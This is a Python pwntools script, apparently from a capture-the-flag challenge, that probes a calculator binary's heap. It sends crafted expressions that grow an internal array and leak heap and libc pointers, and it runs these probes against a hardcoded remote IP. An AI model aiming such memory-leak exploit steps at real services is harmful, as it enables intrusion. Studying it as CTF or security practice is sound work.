#!/usr/bin/env python3
"""
Debug heap layout to understand why we're not getting libc leaks.
"""
from pwn import *

context.log_level = 'debug' if args.DEBUG else 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        if args.GDB:
            return gdb.debug('./calc/chall', '''
                break *0x4028de
                break *0x405628
                continue
            ''')
        return process('./calc/chall')

def send_expr(p, expr, timeout=5):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=timeout)
        p.sendline(expr.encode() if isinstance(expr, str) else expr)
        line = p.recvline(timeout=timeout)
        if b'Result = ' in line:
            result = line.split(b'Result = ')[1].strip()
            try:
                return int(result.decode())
            except:
                return result.decode()
        return line.decode().strip()
    except Exception as e:
        return f"ERROR: {e}"

def reset(p):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=3)
        p.sendline(b'reset')
    except:
        pass

def to_unsigned(val, bits=128):
    if val < 0:
        return val + (1 << bits)
    return val

def analyze_leak(name, val, expected):
    """Analyze a leak value"""
    leaked = to_unsigned(val - expected, 128)
    low = leaked & ((1 << 64) - 1)
    high = (leaked >> 64) & ((1 << 64) - 1)

    log.info(f"{name}:")
    log.info(f"  Raw result: {val}")
    log.info(f"  Expected: {expected}")
    log.info(f"  Diff (Int128): low=0x{low:016x}, high=0x{high:016x}")

    # Analyze low bytes
    if 0x7f0000000000 <= low <= 0x7fffffffffff:
        log.success(f"  LOW is LIBC address!")
    elif 0x500000000 <= low <= 0x600000000000:
        log.info(f"  LOW looks like heap pointer (PIE)")
    elif low < 0x10000:
        log.info(f"  LOW is small value")
    else:
        log.info(f"  LOW is unknown pattern")

    return low, high

def main():
    p = conn()

    log.info("=== Heap Debug ===")

    # Test 1: Simple heap leak
    log.info("\n[Test 1] Simple heap leak (cap 1->2->4)")
    target = 77777
    send_expr(p, str(target))
    r = send_expr(p, f"1+2+{target}")
    if isinstance(r, int):
        analyze_leak("Simple", r, 3 + target)

    reset(p)

    # Test 2: Grow to various caps and test
    for target_cap in [8, 16, 32, 64, 128]:
        reset(p)
        log.info(f"\n[Test] Cap={target_cap} leak")

        # Grow to target cap
        target = 88888
        send_expr(p, str(target))
        entries_needed = target_cap // 2 + 1  # Need size > cap/2 to be at target cap
        for i in range(1, entries_needed):
            send_expr(p, str(100000 + i))

        log.info(f"  Added {entries_needed} entries")

        # Try to trigger leak
        r = send_expr(p, f"1+2+{target}")
        if isinstance(r, int):
            low, high = analyze_leak(f"Cap{target_cap}", r, 3 + target)

            # Check for libc signature
            if 0x7f0000000000 <= low <= 0x7fffffffffff:
                log.success(f"LIBC FOUND at cap={target_cap}!")
                break

    # Test 3: After many operations
    reset(p)
    log.info("\n[Test 3] After large growth + reset")

    # Grow large
    send_expr(p, "111111")
    for i in range(100):
        send_expr(p, str(200000 + i))

    reset(p)

    # Now test simple pattern
    target = 55555
    send_expr(p, str(target))
    r = send_expr(p, f"1+2+{target}")
    if isinstance(r, int):
        analyze_leak("PostLarge", r, 3 + target)

    # Test 4: Direct test on remote
    if not args.REMOTE:
        log.info("\n[Test 4] Remote test")
        p.close()
        p = remote('34.162.229.67', 5000)

        target = 12345
        send_expr(p, str(target))
        r = send_expr(p, f"1+2+{target}")
        if isinstance(r, int):
            analyze_leak("Remote", r, 3 + target)

        reset(p)

        # Remote with large growth
        send_expr(p, "111111")
        for i in range(80):
            send_expr(p, str(200000 + i))

        # Test after growth
        new_target = 99999
        send_expr(p, str(new_target))
        r = send_expr(p, f"1+2+{new_target}")
        if isinstance(r, int):
            analyze_leak("RemoteLarge", r, 3 + new_target)

        p.close()

    log.info("\n=== Done ===")

if __name__ == '__main__':
    main()
